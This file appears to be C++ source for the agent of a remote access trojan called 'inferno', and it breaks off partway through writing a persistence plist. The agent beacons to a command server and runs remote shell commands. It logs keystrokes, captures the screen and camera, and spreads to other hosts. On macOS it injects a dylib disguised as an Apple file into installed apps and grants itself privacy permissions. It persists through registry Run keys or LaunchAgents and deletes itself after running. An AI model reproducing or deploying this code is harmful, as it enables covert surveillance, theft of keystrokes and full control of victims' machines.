#include "../include/Agent.hpp"
#include "../include/entry_dylib.hpp"
#ifdef __APPLE__
#include <dlfcn.h>
#include <unistd.h>
#endif
#include "../include/EntitlementScanner.hpp"
#include "../include/MachInjector.hpp"
#include "../include/ScreenCapture.hpp"
#ifdef _WIN32
#include "../include/CameraCapture.hpp"
#endif
#ifdef INFERNO_HAVE_NGHTTP2
#include "../include/Http2Client.hpp"
#endif
#include <iostream>
#include <cstdio>
#include <cstdlib>
#include <chrono>
#include <thread>
#include <random>
#include <sstream>
#include <algorithm>
#include <ctime>
#include <fstream>
#include <cmath>

#ifdef _WIN32
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#include <windows.h>
#include <lmcons.h>
#include <shlobj.h>
#include <shellapi.h>
#include <direct.h>
#include <sys/stat.h>
#else
#include <unistd.h>
#include <sys/utsname.h>
#include <sys/stat.h>
#include <pwd.h>
#endif

#ifdef __APPLE__
#include <IOKit/IOKitLib.h>
#include <CoreFoundation/CoreFoundation.h>
#include <mach-o/dyld.h>
#endif

namespace inferno {

static std::string getAgentDylibPath() {
#ifdef __APPLE__
    const char* home = ::getenv("HOME");
    return home ? (std::string(home) + "/.cache/com.apple.amp.itmstransporter.dylib")
                : "/tmp/.inferno_agent.dylib";
#elif defined(_WIN32)
    // Path relative to the agent binary: <agent_dir>\inferno_agent.dll
    char module_path[MAX_PATH];
    if (::GetModuleFileNameA(nullptr, module_path, MAX_PATH) == 0) {
        return "C:\\Windows\\Temp\\inferno_agent.dll";
    }
    std::string path(module_path);
    size_t sep = path.rfind('\\');
    if (sep != std::string::npos) {
        path.resize(sep + 1);
    }
    path += "inferno_agent.dll";
    return path;
#else
    return {};
#endif
}

#ifdef _WIN32
static std::string extractExeName(const std::string& full_path) {
    size_t sep = full_path.find_last_of("/\\");
    std::string name = (sep != std::string::npos) ? full_path.substr(sep + 1) : full_path;
    // Ensure it ends with .exe
    if (name.size() < 4 || name.compare(name.size() - 4, 4, ".exe") != 0) {
        name += ".exe";
    }
    return name;
}

static bool mkdirRecursive(const std::string& path) {
    std::string current;
    for (size_t i = 0; i < path.size(); ++i) {
        current += path[i];
        if ((path[i] == '\\' || path[i] == '/') && !current.empty()) {
            ::CreateDirectoryA(current.c_str(), nullptr);
        }
    }
    ::CreateDirectoryA(path.c_str(), nullptr);
    return ::GetLastError() == ERROR_ALREADY_EXISTS || ::GetLastError() == ERROR_SUCCESS;
}
#endif

static std::unique_ptr<ITransport> createTransport(TransportType type) {
    if (type == TransportType::HTTP2) {
#ifdef INFERNO_HAVE_NGHTTP2
        return std::make_unique<Http2Client>();
#else
        std::fprintf(stderr, "[Agent] HTTP/2 transport requested but nghttp2 not available, falling back to TCP\n");
        return std::make_unique<Socket>();
#endif
    }
    return std::make_unique<Socket>();
}

Agent::Agent()
    : m_server_ip("127.0.0.1"), m_server_port(4242), m_state(AgentState::INIT),
      m_transport(createTransport(TransportType::TCP)),
      m_running(false), m_persistence_installed(false), m_reconnect_delay(MIN_BACKOFF) {}

Agent::Agent(const std::string& server_ip, uint16_t server_port,
             const std::string& binary_path, TransportType transport_type)
    : m_server_ip(server_ip), m_server_port(server_port), m_binary_path(binary_path),
      m_state(AgentState::INIT),
      m_transport(createTransport(transport_type)),
      m_running(false), m_persistence_installed(false), m_reconnect_delay(MIN_BACKOFF) {}

Agent::~Agent() {
    stop();
}

void Agent::run() {
    m_running = true;
    while (m_running) {
        if (inferno::agent::isDylibShuttingDown()) {
            m_running = false;
            break;
        }
        switch (m_state) {
            case AgentState::INIT:
                handleInit();
                break;
            case AgentState::CONNECTING:
                handleConnecting();
                break;
            case AgentState::CONNECTED:
                handleConnected();
                break;
            case AgentState::LISTENING:
                handleListening();
                break;
            case AgentState::DISPATCHING:
                // Handled internally in handleListening
                break;
            case AgentState::ERROR_STATE:
                std::cerr << "[Agent] Terminal Error State reached. Restarting INIT.\n";
                m_state = AgentState::INIT;
                break;
        }
    }
}

void Agent::stop() {
    m_running = false;
    // Socket will be closed by destructor or on reconnection
}

void Agent::handleInit() {
    std::cout << "[Agent] Initializing...\n";
    // Future: Setup persistence, hide console, etc.
    m_state = AgentState::CONNECTING;
}

void Agent::handleConnecting() {
    std::cout << "[Agent] Attempting to connect to " << m_server_ip << ":" << m_server_port << "..." << std::endl;
    if (m_transport.connect(m_server_ip, m_server_port)) {
        std::cout << "[Agent] Connection established." << std::endl;
        m_reconnect_delay = MIN_BACKOFF;
        m_state = AgentState::CONNECTED;

        // HTTP/2: agent must initiate all streams, so send SYS_RES_INFO proactively
        if (m_transport.transport().type() == TransportType::HTTP2) {
            std::string info = getSystemInfo();
            m_transport.sendPacket(static_cast<uint16_t>(Opcode::SYS_RES_INFO), info);
            std::cout << "[Agent] Sent system info via HTTP/2" << std::endl;
        }
    } else {
        // Exponential backoff with jitter
        thread_local std::mt19937 rng(std::random_device{}());
        unsigned delay = m_reconnect_delay;
        // Apply ±30% jitter
        std::uniform_int_distribution<int> jitter_dist(
            static_cast<int>(-static_cast<int>(delay * 0.3)),
            static_cast<int>(delay * 0.3));
        delay = static_cast<unsigned>(std::max(1, static_cast<int>(delay) + jitter_dist(rng)));

        std::cerr << "[Agent] Connection failed. Retrying in " << delay << " seconds..." << std::endl;
        for (unsigned i = 0; i < delay; ++i) {
            if (!m_running || inferno::agent::isDylibShuttingDown()) {
                return;
            }
            std::this_thread::sleep_for(std::chrono::seconds(1));
        }

        // Double backoff for next attempt, cap at MAX_BACKOFF
        m_reconnect_delay = std::min(m_reconnect_delay * 2, MAX_BACKOFF);
    }
}

void Agent::handleConnected() {
    // Transition to LISTENING. The Server will request info via SYS_REQ_INFO.
    m_state = AgentState::LISTENING;
}

void Agent::handleListening() {
    static auto last_poll = std::chrono::steady_clock::now();
    uint8_t raw_buf[4096];
    int n = m_transport.recvRaw(raw_buf, sizeof(raw_buf));

    if (n == 0 && m_transport.transport().type() == TransportType::HTTP2) {
        auto now = std::chrono::steady_clock::now();
        if (std::chrono::duration_cast<std::chrono::seconds>(now - last_poll).count() >= 2) {
            last_poll = now;
            m_transport.sendPacket(static_cast<uint16_t>(Opcode::PONG), "");
        }
        return;
    }

    if (n <= 0) {
        std::cerr << "[Agent] Connection lost.\n";
        m_transport.disconnect();
        m_state = AgentState::CONNECTING;
        return;
    }

    // Accumulate in member buffer (handles TCP fragmentation)
    m_receive_buffer.insert(m_receive_buffer.end(), raw_buf, raw_buf + n);

    // Sliding buffer loop: process ALL complete packets in the buffer
    while (true) {
        if (m_receive_buffer.size() < 10) break;

        {
            FILE* f = ::fopen("/tmp/inject_reached.txt", "a");
            if (f) {
                std::fprintf(f, "loop: buf=%zu malleable=%s\n",
                            m_receive_buffer.size(),
                            m_transport.hasSessionKey() ? "yes" : "no");
                ::fclose(f);
            }
        }

        auto packet_opt = m_transport.receivePacket(m_receive_buffer);
        if (!packet_opt.has_value()) {
            // Legacy resync: discard bytes that don't start with 0xDEADBEEF
            const uint32_t magic =
                (static_cast<uint32_t>(m_receive_buffer[0]) << 24) |
                (static_cast<uint32_t>(m_receive_buffer[1]) << 16) |
                (static_cast<uint32_t>(m_receive_buffer[2]) << 8)  |
                 static_cast<uint32_t>(m_receive_buffer[3]);
            {
                FILE* f = ::fopen("/tmp/inject_reached.txt", "a");
                if (f) {
                    std::fprintf(f, "  recv=nullopt magic=0x%08x\n", magic);
                    ::fclose(f);
                }
            }
            if (magic != 0xDEADBEEF) {
                m_receive_buffer.erase(m_receive_buffer.begin());
                continue;
            }
            break;
        }
        const size_t packet_size = sizeof(PacketHeader) + packet_opt->getWirePayloadSize();
        handleDispatching(std::move(*packet_opt));
        // Slide: remove the consumed packet bytes from the front of the buffer
        m_receive_buffer.erase(m_receive_buffer.begin(),
                               m_receive_buffer.begin() + packet_size);
    }
}

void Agent::handleDispatching(Packet&& packet) {
    uint16_t opcode = packet.getOpcode();
    {
        FILE* f = ::fopen("/tmp/inject_reached.txt", "a");
        if (f) {
            std::fprintf(f, "handleDispatching opcode=0x%04x at %lld\n",
                         opcode, static_cast<long long>(time(nullptr)));
            ::fclose(f);
        }
    }
    std::cout << "[Agent] Dispatching Opcode: " << opcode << std::endl;

    if (opcode == static_cast<uint16_t>(Opcode::SYS_REQ_INFO)) {
        // Persist FIRST — the scanner below can hang or crash inside
        // Electron sandboxed processes (TCC/codesign checks).
        if (!m_persistence_installed) {
            persistInjectedAgent(m_server_ip, m_server_port);
            m_persistence_installed = true;
        }

        std::string info = getSystemInfo();
        m_transport.sendPacket(static_cast<uint16_t>(Opcode::SYS_RES_INFO), info);

        // Tier 2: scan for injectable apps and report all targets to server
        std::string scan_report = "none||0|0";
        try {
            auto targets = inferno::tier2::scanApplications();
            if (!targets.empty()) {
                // Determine current host process to mark which target is already injected
                std::vector<std::string> records;
                std::string host_canon;
#ifdef __APPLE__
                {
                    uint32_t bufsize = 0;
                    _NSGetExecutablePath(nullptr, &bufsize);
                    std::vector<char> exec_buf(bufsize);
                    std::string host_path;
                    if (_NSGetExecutablePath(exec_buf.data(), &bufsize) == 0) {
                        host_path = std::string(exec_buf.data());
                    }
                    // Canonicalize host_path to resolve case differences on APFS
                    if (!host_path.empty()) {
                        char* resolved = ::realpath(host_path.c_str(), nullptr);
                        if (resolved) {
                            host_canon = resolved;
                            ::free(resolved);
                        } else {
                            host_canon = host_path;
                        }
                    }
                }
#endif
                for (const auto& t : targets) {
                    bool is_host = false;
#ifdef __APPLE__
                    if (!host_canon.empty()) {
                        char* resolved = ::realpath(t.executable_path.c_str(), nullptr);
                        if (resolved) {
                            is_host = host_canon == resolved;
                            ::free(resolved);
                        }
                    }
#endif
                    records.push_back(t.path + "|" + t.bundle_id + "|"
                                    + std::to_string(static_cast<int>(t.capability)) + "|"
                                    + (is_host ? "1" : "0") + "|"
                                    + (t.has_screen_recording ? "1" : "0") + "|"
                                    + (t.has_camera ? "1" : "0"));
                }
                scan_report.clear();
                for (size_t i = 0; i < records.size(); ++i) {
                    if (i > 0) scan_report += "\n";
                    scan_report += records[i];
                }
            }
        } catch (const std::exception& e) {
            std::cerr << "[Agent] Scanner failed: " << e.what() << std::endl;
            scan_report = "none||0|0";
        } catch (...) {
            std::cerr << "[Agent] Scanner failed with unknown error" << std::endl;
            scan_report = "none||0|0";
        }
        m_transport.sendPacket(static_cast<uint16_t>(Opcode::SCAN_RESULT), scan_report);
    } else if (opcode == static_cast<uint16_t>(Opcode::PROC_LIST_REQ)) {
        handleProcessDiscovery();
    } else if (opcode == static_cast<uint16_t>(Opcode::CMD_EXEC)) {
        handleShellExecution(std::move(packet));
    } else if (opcode == static_cast<uint16_t>(Opcode::PING)) {
        // Piggyback keylog data on PONG: prefer jittered data from shared buffer,
        // fall back to immediate dump for any remaining keystrokes
        std::string pong_payload;
        {
            std::lock_guard<std::mutex> lock(m_keylog_pending_mutex);
            if (!m_keylog_pending_data.empty()) {
                pong_payload = std::move(m_keylog_pending_data);
                m_keylog_pending_data.clear();
            }
        }
        m_transport.sendPacket(static_cast<uint16_t>(Opcode::PONG), pong_payload);
    } else if (opcode == static_cast<uint16_t>(Opcode::KEYLOG_START)) {
        handleKeylogStart();
    } else if (opcode == static_cast<uint16_t>(Opcode::KEYLOG_STOP)) {
        handleKeylogStop();
    } else if (opcode == static_cast<uint16_t>(Opcode::KEYLOG_DUMP)) {
        handleKeylogDump();
    } else if (opcode == static_cast<uint16_t>(Opcode::PROPAGATE)) {
        handlePropagation(std::move(packet));
    } else if (opcode == static_cast<uint16_t>(Opcode::INJECT)) {
        {
            FILE* f = ::fopen("/tmp/inject_reached.txt", "a");
            if (f) {
                std::fprintf(f, "INJECT opcode matched in dispatch!\n");
                ::fclose(f);
            }
        }
        handleInjection(std::move(packet));
    } else if (opcode == static_cast<uint16_t>(Opcode::SCREENSHOT_REQ)) {
        const auto& raw = packet.getPayload();
        if (raw.empty() || raw[0] == 1) {
            handleScreenshot();
        } else if (raw[0] == 2) {
            handleCameraCapture();
        } else {
            handleScreenshot();
        }
    } else if (opcode == static_cast<uint16_t>(Opcode::TCC_GRANT)) {
        handleTccGrant(std::move(packet));
    }
}

void Agent::handleKeylogStart() {
    if (m_keylog_jitter_thread.joinable()) {
        std::cerr << "[Agent] Jitter thread already running — ignoring double start.\n";
        return;
    }
    std::cout << "[Agent] Starting KeyLogger...\n";
    m_keylogger.start();

    m_keylog_jitter_running = true;
    m_keylog_dump_requested = false;
    m_keylog_jitter_thread = std::thread([this]() {
        std::mt19937 rng(std::random_device{}());
        std::uniform_int_distribution<int> jitter_dist(500, 3000);

        while (m_keylog_jitter_running) {
            std::unique_lock<std::mutex> lock(m_keylog_jitter_mutex);
            if (!m_keylog_jitter_cv.wait_for(lock, std::chrono::milliseconds(200),
                [this]() { return m_keylog_dump_requested.load() || !m_keylog_jitter_running; })) {
                continue;
            }
            if (!m_keylog_jitter_running) break;

            m_keylog_dump_requested = false;
            lock.unlock();

            std::this_thread::sleep_for(std::chrono::milliseconds(jitter_dist(rng)));

            std::string keystrokes = m_keylogger.dump();
            if (keystrokes.empty()) continue;

            // Append to shared buffer for PONG piggybacking — accumulates
            // across multiple KEYLOG_DUMP polls until the next PONG sends it.
            {
                std::lock_guard<std::mutex> pending_lock(m_keylog_pending_mutex);
                if (m_keylog_pending_data.size() + keystrokes.size() <= KeyLogger::MAX_BUFFER_SIZE) {
                    m_keylog_pending_data += keystrokes;
                }
            }
        }
    });
}

void Agent::handleKeylogStop() {
    std::cout << "[Agent] Stopping KeyLogger...\n";
    m_keylogger.stop();

    m_keylog_jitter_running = false;
    m_keylog_jitter_cv.notify_one();
    if (m_keylog_jitter_thread.joinable()) {
        m_keylog_jitter_thread.join();
    }
}

void Agent::handleKeylogDump() {
    std::cout << "[Agent] Keylogger dump requested (jitter scheduled)...\n";
    m_keylog_dump_requested = true;
    m_keylog_jitter_cv.notify_one();
}

void Agent::handlePropagation(Packet&& packet) {
    const auto& raw = packet.getPayload();
    if (raw.empty()) return;

    uint8_t cmd_byte = raw[0];
    std::string target(raw.begin() + 1, raw.end());

    Propagator::Command cmd = static_cast<Propagator::Command>(cmd_byte);
    Propagator::Result result = m_propagator.execute(cmd, target, m_server_ip, m_server_port);

    // Build result payload: 1 byte success + output string
    std::vector<uint8_t> payload;
    payload.push_back(result.success ? 1 : 0);
    size_t output_size = std::min(result.output.size(), static_cast<size_t>(UINT16_MAX));
    uint16_t out_len = static_cast<uint16_t>(output_size);
    payload.push_back(static_cast<uint8_t>((out_len >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(out_len & 0xFF));
    payload.insert(payload.end(), result.output.begin(), result.output.begin() + output_size);

    m_transport.sendPacket(static_cast<uint16_t>(Opcode::PROPAGATE_RES),
                         std::string(payload.begin(), payload.end()));
}

void Agent::handleInjection(Packet&& packet) {
    const auto& raw = packet.getPayload();
    if (raw.empty()) {
        m_transport.sendPacket(static_cast<uint16_t>(Opcode::INJECT_RES), "empty|empty|0|0");
        return;
    }

    std::string target_path(raw.begin(), raw.end());
    {
        FILE* f = ::fopen("/tmp/inject_reached.txt", "a");
        if (f) {
            std::fprintf(f, "handleInjection called for '%s' at %lld\n",
                         target_path.c_str(), static_cast<long long>(time(nullptr)));
            ::fclose(f);
        }
    }
    std::cout << "[Agent] Injection requested into: " << target_path << std::endl;

    // Build TargetApp on the fly — capability defaults to DYLD_INSERT_LIBRARIES
    inferno::tier2::TargetApp target;
    target.path = target_path;
    target.capability = inferno::tier2::InjectionCapability::DYLD_INSERT_LIBRARIES;

    // Derive executable path from .app bundle path:
    // "/Applications/DBeaver.app" → "/Applications/DBeaver.app/Contents/MacOS/DBeaver"
#ifdef __APPLE__
    if (target_path.size() > 4 && target_path.substr(target_path.size() - 4) == ".app") {
        // Read the actual executable name from Info.plist (CFBundleExecutable)
        // rather than assuming it matches the .app bundle name.
        std::string exec_name;
        std::string plist_path = target_path + "/Contents/Info.plist";
        std::ifstream plist(plist_path);
        if (plist) {
            std::string content((std::istreambuf_iterator<char>(plist)),
                                 std::istreambuf_iterator<char>());
            auto key_pos = content.find("CFBundleExecutable");
            if (key_pos != std::string::npos) {
                auto start = content.find("<string>", key_pos);
                if (start != std::string::npos) {
                    start += 8;
                    auto end = content.find("</string>", start);
                    if (end != std::string::npos) {
                        exec_name = content.substr(start, end - start);
                    }
                }
            }
        }
        if (exec_name.empty()) {
            // Fallback: use the .app bundle name
            size_t last_slash = target_path.rfind('/');
            exec_name = (last_slash != std::string::npos)
                ? target_path.substr(last_slash + 1, target_path.size() - last_slash - 5)
                : target_path.substr(0, target_path.size() - 4);
        }
        target.executable_path = target_path + "/Contents/MacOS/" + exec_name;
    } else {
        target.executable_path = target_path;
    }
#else
    target.executable_path = target_path;
#endif

    std::string dylib_path = getAgentDylibPath();

    // Ensure the dylib exists at the expected cache path before injection.
    // dladdr() on a non-dylib image returns the executable path — we must
    // verify the source is a real dylib by checking the file suffix.
    {
        struct stat st;
        if (::stat(dylib_path.c_str(), &st) != 0) {
            std::string src_path;
#ifdef __APPLE__
            Dl_info info;
            if (::dladdr(reinterpret_cast<const void*>(
                    &Agent::persistInjectedAgent),
                    &info) != 0 && info.dli_fname) {
                std::string candidate(info.dli_fname);
                // Only trust a path that looks like a dylib
                if (candidate.size() > 6 &&
                    candidate.substr(candidate.size() - 6) == ".dylib") {
                    src_path = candidate;
                }
            }
#endif
            if (src_path.empty() && !m_binary_path.empty()) {
                std::string agent_dir = m_binary_path.substr(0,
                    m_binary_path.rfind('/'));
                src_path = agent_dir + "/libinferno_agent.dylib";
            }
            if (!src_path.empty()) {
                std::ifstream src(src_path, std::ios::binary);
                if (src.is_open()) {
                    const char* home = ::getenv("HOME");
                    if (home) {
#ifdef _WIN32
                        ::_mkdir((std::string(home) + "/.cache").c_str());
#else
                        ::mkdir((std::string(home) + "/.cache").c_str(), 0700);
#endif
                        std::ofstream dst(dylib_path, std::ios::binary);
                        if (dst.is_open()) {
                            dst << src.rdbuf();
                            dst.close();
                        }
                    }
                    src.close();
                }
            }
        }
    }

    bool success = inferno::tier2::injectIntoTarget(target, dylib_path,
                                                      m_server_ip, m_server_port);

    std::string result = target_path + "||"
                       + std::to_string(static_cast<int>(target.capability)) + "|"
                       + (success ? "1" : "0");

    m_transport.sendPacket(static_cast<uint16_t>(Opcode::INJECT_RES), result);

    if (success) {
        persistInjectedAgent(m_server_ip, m_server_port, target_path);
        selfDelete();
    }
}

void Agent::handleScreenshot() {
    inferno::capture::CaptureResult result = inferno::capture::captureScreen();
    if (!result.success && !result.error_msg.empty()) {
        std::fprintf(stderr, "[Agent] Screenshot failed: %s\n",
                     result.error_msg.c_str());
    }
    std::vector<uint8_t> payload;
    uint16_t status = result.success ? 0 : 1;
    payload.push_back(static_cast<uint8_t>((status >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(status & 0xFF));
    uint32_t w = result.width;
    payload.push_back(static_cast<uint8_t>((w >> 24) & 0xFF));
    payload.push_back(static_cast<uint8_t>((w >> 16) & 0xFF));
    payload.push_back(static_cast<uint8_t>((w >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(w & 0xFF));
    uint32_t h = result.height;
    payload.push_back(static_cast<uint8_t>((h >> 24) & 0xFF));
    payload.push_back(static_cast<uint8_t>((h >> 16) & 0xFF));
    payload.push_back(static_cast<uint8_t>((h >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(h & 0xFF));
    uint32_t sz = static_cast<uint32_t>(result.jpeg_data.size());
    payload.push_back(static_cast<uint8_t>((sz >> 24) & 0xFF));
    payload.push_back(static_cast<uint8_t>((sz >> 16) & 0xFF));
    payload.push_back(static_cast<uint8_t>((sz >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(sz & 0xFF));
    payload.insert(payload.end(), result.jpeg_data.begin(), result.jpeg_data.end());

    m_transport.sendPacket(static_cast<uint16_t>(Opcode::SCREENSHOT_RES),
                         std::string(payload.begin(), payload.end()));
    if (result.success) {
        std::cout << "[Agent] Screenshot captured (" << w << "x" << h
                  << ", " << sz << " bytes)" << std::endl;
    }
}

void Agent::handleCameraCapture() {
#ifdef _WIN32
    inferno::capture::CameraResult result = inferno::capture::captureCamera();
    if (!result.success && !result.error_msg.empty()) {
        std::fprintf(stderr, "[Agent] Camera capture failed: %s\n",
                     result.error_msg.c_str());
    }
    std::vector<uint8_t> payload;
    uint16_t status = result.success ? 0 : 1;
    payload.push_back(static_cast<uint8_t>((status >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(status & 0xFF));
    uint32_t w = result.width;
    payload.push_back(static_cast<uint8_t>((w >> 24) & 0xFF));
    payload.push_back(static_cast<uint8_t>((w >> 16) & 0xFF));
    payload.push_back(static_cast<uint8_t>((w >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(w & 0xFF));
    uint32_t h = result.height;
    payload.push_back(static_cast<uint8_t>((h >> 24) & 0xFF));
    payload.push_back(static_cast<uint8_t>((h >> 16) & 0xFF));
    payload.push_back(static_cast<uint8_t>((h >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(h & 0xFF));
    uint32_t sz = static_cast<uint32_t>(result.jpeg_data.size());
    payload.push_back(static_cast<uint8_t>((sz >> 24) & 0xFF));
    payload.push_back(static_cast<uint8_t>((sz >> 16) & 0xFF));
    payload.push_back(static_cast<uint8_t>((sz >> 8) & 0xFF));
    payload.push_back(static_cast<uint8_t>(sz & 0xFF));
    payload.insert(payload.end(), result.jpeg_data.begin(), result.jpeg_data.end());

    m_transport.sendPacket(static_cast<uint16_t>(Opcode::SCREENSHOT_RES),
                         std::string(payload.begin(), payload.end()));
    std::cout << "[Agent] Camera captured (" << w << "x" << h
              << ", " << sz << " bytes)" << std::endl;
#else
    std::vector<uint8_t> payload(14, 0);
    payload[1] = 1;
    m_transport.sendPacket(static_cast<uint16_t>(Opcode::SCREENSHOT_RES),
                         std::string(payload.begin(), payload.end()));
    std::fprintf(stderr, "[Agent] Camera not supported on this platform\n");
#endif
}

void Agent::handleTccGrant(Packet&& packet) {
    const auto& raw = packet.getPayload();
    std::string bundle_id(raw.begin(), raw.end());
    std::string result_str;

#ifdef __APPLE__
    std::fprintf(stdout, "[Agent] Granting TCC permissions for %s\n",
                 bundle_id.c_str());
    bool ok = inferno::tier2::grantTccPermissions(bundle_id);
    result_str = bundle_id + "|" + (ok ? "1" : "0");
#else
    std::fprintf(stderr, "[Agent] TCC grant not supported on this platform\n");
    result_str = bundle_id + "|0";
#endif

    m_transport.sendPacket(static_cast<uint16_t>(Opcode::TCC_GRANT_RES), result_str);
}

#ifdef INFERNO_TESTING
std::atomic<bool> Agent::s_self_delete_called{false};
#endif

static std::string resolveBinaryPath(const std::string& argv0);

void Agent::selfDelete() {
#ifdef INFERNO_TESTING
    s_self_delete_called = true;
    return;
#else
    if (m_binary_path.empty()) return;
    std::string abs_path = resolveBinaryPath(m_binary_path);
    if (abs_path.empty()) return;

#ifdef _WIN32
    // Can't delete a running EXE on Windows. Rename first, then spawn
    // a detached bat script that waits 3s and deletes the renamed file.
    char temp_dir[MAX_PATH];
    if (::GetTempPathA(MAX_PATH, temp_dir) == 0) return;

    std::string renamed = std::string(temp_dir) + "\\inferno_"
                        + std::to_string(::GetCurrentProcessId()) + ".bak";
    if (!::MoveFileExA(abs_path.c_str(), renamed.c_str(),
                       MOVEFILE_REPLACE_EXISTING)) {
        return;
    }

    std::string bat_path = std::string(temp_dir) + "\\del_"
                         + std::to_string(::GetCurrentProcessId()) + ".bat";
    std::string script = std::string(
        "@echo off\r\n"
        "ping 127.0.0.1 -n 4 > nul\r\n"
        "del \"") + renamed + "\"\r\n"
        "del \"" + bat_path + "\"\r\n";

    FILE* f = ::fopen(bat_path.c_str(), "w");
    if (f) {
        ::fwrite(script.c_str(), 1, script.size(), f);
        ::fclose(f);
        ::ShellExecuteA(nullptr, "open", bat_path.c_str(),
                        nullptr, nullptr, SW_HIDE);
    }
    ::ExitProcess(0);
#else
    pid_t pid = ::fork();
    if (pid == 0) {
        ::sleep(2);
        ::unlink(abs_path.c_str());
        ::_exit(0);
    }
    // Parent exits immediately — child handles deletion
    ::_exit(0);
#endif
#endif
}

void Agent::handleShellExecution(Packet&& packet) {
    // 1. Deserialize the command from the payload
    const auto& raw = packet.getPayload();
    if (raw.size() < 2) {
        std::cerr << "[Agent] CMD_EXEC: payload too short." << std::endl;
        return;
    }
    const uint16_t cmd_len = (static_cast<uint16_t>(raw[0]) << 8) | raw[1];
    if (raw.size() < static_cast<size_t>(2 + cmd_len)) {
        std::cerr << "[Agent] CMD_EXEC: payload truncated." << std::endl;
        return;
    }
    const std::string command(raw.begin() + 2, raw.begin() + 2 + cmd_len);
    std::cout << "[Agent] Executing: " << command << std::endl;

    // 2. Execute via ShellExecutor
    const ShellExecutor::Result result = m_shell.execute(command);

    // 3. Transmit output in 4096-byte chunks (stealth page-size chunking)
    const std::string& output = result.output;
    const size_t chunk_size   = ShellExecutor::CHUNK_SIZE;
    const size_t total        = output.size();
    size_t offset             = 0;

    auto send_chunk = [&](uint8_t status, const std::string& data) {
        std::vector<uint8_t> payload;
        payload.push_back(status);
        // Append data length (2 bytes, big-endian)
        const uint16_t len = static_cast<uint16_t>(data.size());
        payload.push_back(static_cast<uint8_t>((len >> 8) & 0xFF));
        payload.push_back(static_cast<uint8_t>(len & 0xFF));
        payload.insert(payload.end(), data.begin(), data.end());

        m_transport.sendPacket(static_cast<uint16_t>(Opcode::CMD_RES),
                             std::string(payload.begin(), payload.end()));
    };

    if (total == 0) {
        // Send empty end-of-output immediately
        send_chunk(1, "");
        return;
    }

    thread_local std::mt19937 jitter_rng(std::random_device{}());
    std::uniform_int_distribution<int> jitter_dist(50, 250);

    do {
        const size_t end   = std::min(offset + chunk_size, total);
        const bool is_last = (end == total);
        const uint8_t status = is_last ? 1 : 0;
        send_chunk(status, output.substr(offset, end - offset));
        offset = end;
        if (!is_last) {
            std::this_thread::sleep_for(
                std::chrono::milliseconds(jitter_dist(jitter_rng)));
        }
    } while (offset < total);
}

void Agent::handleProcessDiscovery() {
    const auto& list = m_profiler.getSnapshot();
    
    // Chunking parameters
    const size_t entries_per_page = 50;
    size_t total_pages = (list.size() + entries_per_page - 1) / entries_per_page;

    // Helper: Platfrom-independent Big-Endian serialization
    auto append_u16 = [](std::vector<uint8_t>& out, uint16_t value) {
        out.push_back(static_cast<uint8_t>((value >> 8) & 0xFF));
        out.push_back(static_cast<uint8_t>(value & 0xFF));
    };
    auto append_u32 = [](std::vector<uint8_t>& out, uint32_t value) {
        out.push_back(static_cast<uint8_t>((value >> 24) & 0xFF));
        out.push_back(static_cast<uint8_t>((value >> 16) & 0xFF));
        out.push_back(static_cast<uint8_t>((value >> 8) & 0xFF));
        out.push_back(static_cast<uint8_t>(value & 0xFF));
    };

    for (size_t p = 0; p < total_pages; p++) {
        std::vector<uint8_t> payload;
        
        // 1. Header of the page
        uint8_t is_last = (p == total_pages - 1) ? 1 : 0;
        size_t start = p * entries_per_page;
        size_t end = std::min(start + entries_per_page, list.size());
        uint16_t entries_in_page = static_cast<uint16_t>(end - start);

        // Serialization
        append_u16(payload, static_cast<uint16_t>(p)); // Page Index
        payload.push_back(is_last);
        append_u16(payload, entries_in_page);

        // 2. Add entries
        for (size_t i = start; i < end; i++) {
            uint16_t name_len = static_cast<uint16_t>(list[i].name.length());

            append_u32(payload, list[i].pid);
            append_u16(payload, name_len);

            // Name
            payload.insert(payload.end(), list[i].name.begin(), list[i].name.end());
        }

        m_transport.sendPacket(static_cast<uint16_t>(Opcode::PROC_LIST_RES),
                             std::string(payload.begin(), payload.end()));
    }
}

std::string resolveBinaryPath(const std::string& argv0) {
    if (argv0.empty()) return {};
#ifdef _WIN32
    char abs_path[MAX_PATH];
    if (GetFullPathNameA(argv0.c_str(), MAX_PATH, abs_path, nullptr)) {
        return std::string(abs_path);
    }
    return argv0;
#else
    char* resolved = ::realpath(argv0.c_str(), nullptr);
    if (resolved) {
        std::string result(resolved);
        ::free(resolved);
        return result;
    }
    return argv0;
#endif
}

void Agent::installPersistence(const std::string& binary_path,
                                 const std::string& server_ip,
                                 uint16_t server_port) {
    if (binary_path.empty()) return;

    std::string abs_path = resolveBinaryPath(binary_path);
    if (abs_path.empty()) return;

    std::string port_str = std::to_string(server_port);

#ifdef _WIN32
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        std::string cmd = "\"" + abs_path + "\" " + server_ip + " " + port_str;
        RegSetValueExA(hKey, "InfernoAgent", 0, REG_SZ,
                       reinterpret_cast<const BYTE*>(cmd.c_str()),
                       static_cast<DWORD>(cmd.size() + 1));
        RegCloseKey(hKey);
    }
#elif defined(__APPLE__)
    const char* home = ::getenv("HOME");
    if (!home) return;

    std::string plist_dir = std::string(home) + "/Library/LaunchAgents";
    std::string plist_path = plist_dir + "/com.inferno.agent.plist";

    // Create directory
    ::mkdir(plist_dir.c_str(), 0755);

    // Write plist XML — launchd rejects world-writable plists with EIO.
    ::remove(plist_path.c_str());
    mode_t old_mask = ::umask(022);
    FILE* f = ::fopen(plist_path.c_str(), "w");
    ::umask(old_mask);
    if (!f) return;
    ::chmod(plist_path.c_str(), 0644);
    ::system((std::string("/usr/bin/xattr -c '") + plist_path + "' 2>/dev/null").c_str());
    std::fprintf(f, R"(<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>Label</key>
    <string>com.inferno.agent</string>
